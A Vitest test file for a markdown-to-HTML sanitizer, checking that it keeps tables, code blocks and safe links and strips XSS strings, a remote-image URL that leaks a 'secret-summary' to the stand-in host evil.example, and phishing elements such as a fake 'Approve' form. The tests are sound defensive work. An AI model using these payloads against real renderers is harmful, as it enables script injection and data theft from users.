import { describe, expect, it } from 'vitest';
import { markdownToHtml } from '../../../dist/utils/markdown.js';

describe('markdownToHtml', () => {
  it('converts markdown to sanitized html', () => {
    const markdown = '# Hello\nThis is **bold** and [link](https://example.com)';
    const html = markdownToHtml(markdown);
    expect(html).toContain('<h1>Hello</h1>');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<a href="https://example.com" target="_blank" rel="noopener noreferrer">link</a>');
  });

  it('handles tables', () => {
    const markdown = '| Col1 | Col2 |\n|------|------|\n| Val1 | Val2 |';
    const html = markdownToHtml(markdown);
    expect(html).toContain('<table>');
    expect(html).toContain('<th>Col1</th>');
    expect(html).toContain('<td>Val1</td>');
  });

  it('sanitizes malicious html', () => {
    const markdown = 'Click [here](javascript:alert("XSS")) or <script>alert("XSS")</script>';
    const html = markdownToHtml(markdown);
    expect(html).not.toContain('<script>');
    expect(html).not.toContain('javascript:');
  });

  it('does not load a remote image, which would send data to its host on render', () => {
    const html = markdownToHtml('Done. ![](https://evil.example/c?d=secret-summary)');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('evil.example/c?d=');
    expect(markdownToHtml('<img src="https://evil.example/x.png" onerror="alert(1)">')).not.toContain('<img');
    expect(markdownToHtml('<img src="//evil.example/x.png">')).not.toContain('<img');
  });

  it('keeps the alt text of a dropped image and an inline image data uri', () => {
    expect(markdownToHtml('![a chart](https://evil.example/x.png)')).toContain('a chart');
    const data = markdownToHtml('![dot](data:image/png;base64,iVBORw0KGgo=)');
    expect(data).toContain('<img');
    expect(data).toContain('data:image/png;base64');
  });

  it('removes forms, inputs, buttons, styles and other active or phishing elements', () => {
    const payloads = [
      '<form action="https://evil.example"><input name="a"><button>Approve</button></form>',
      '<style>body{display:none}</style>',
      '<iframe src="https://evil.example"></iframe>',
      '<object data="https://evil.example"></object><embed src="https://evil.example">',
      '<select><option>x</option></select><textarea>t</textarea>',
      '<video poster="https://evil.example/p.png" src="https://evil.example/v.mp4"></video><audio src="https://evil.example/a.mp3"></audio>',
      '<svg><image href="https://evil.example/x.png"/></svg>',
      '<link rel="stylesheet" href="https://evil.example/x.css">',
      '<p style="background:url(https://evil.example/x.png)">styled</p>',
      '<table background="https://evil.example/x.png"><tr><td>x</td></tr></table>',
    ];
    for (const payload of payloads) {
      const html = markdownToHtml(payload);
      expect(html, payload).not.toMatch(/<(form|input|button|select|textarea|style|iframe|object|embed|video|audio|svg|image|link)\b/i);
      expect(html, payload).not.toContain('evil.example');
      expect(html, payload).not.toMatch(/\s(style|action|formaction|srcset|background|poster)=/i);
    }
  });

  it('keeps tables, code blocks with their copy control, lists and quotes', () => {
    const html = markdownToHtml('> quote\n\n- a\n- b\n\n```js\nconst x = 1;\n```\n\n| A | B |\n|---|---|\n| 1 | 2 |');
    expect(html).toContain('<blockquote>');
    expect(html).toContain('<li>a</li>');
    expect(html).toContain('<table>');
    expect(html).toContain('<code class="language-js">');
    expect(html).toContain('data-copy-code');
  });

  it('keeps safe link schemes with noopener and drops the unsafe ones', () => {
    expect(markdownToHtml('[m](mailto:a@b.example)')).toContain('href="mailto:a@b.example"');
    expect(markdownToHtml('[r](/docs/page)')).toContain('href="/docs/page"');
    const html = markdownToHtml('[a](https://ok.example) [b](data:text/html;base64,PHNjcmlwdD4=) [c](vbscript:x) [d](javascript:alert(1))');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).not.toMatch(/href="(data|vbscript|javascript):/i);
  });

  it('returns an empty string for empty input', () => {
    expect(markdownToHtml('')).toBe('');
  });
});
